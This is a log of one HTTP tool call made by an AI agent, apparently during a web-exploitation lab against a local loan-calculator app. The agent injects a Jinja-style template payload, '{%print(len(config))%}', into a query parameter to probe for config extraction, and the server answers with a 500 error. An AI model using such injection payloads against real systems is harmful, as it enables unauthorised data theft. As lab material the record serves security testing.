# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_len_func_availability
- **Call ID**: 3JD41NZ82UMGfTRlmJKoFBds8VN

## Parameters

Parameter generation took **23.95s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_len_func_availability",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(len(config))%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  },
  "call_expectations": "~3s, if 200 with numeric loan_principal then len() is available and config accessible (key building block for extraction); if 'forbidden characters' then len keyword is blacklisted; if 500 then len exists but config access triggers error"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(len(config))%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (332 bytes):
GET /total_loan_payments?principal=%7B%25print%28len%28config%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 247ns, connect: 203.215µs, server: 5.132746ms, total: 5.843792ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:332] saved to /home/djx/yakit-projects/temp/http-request-2416103968.txt
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-159145626.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 03:02:00 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
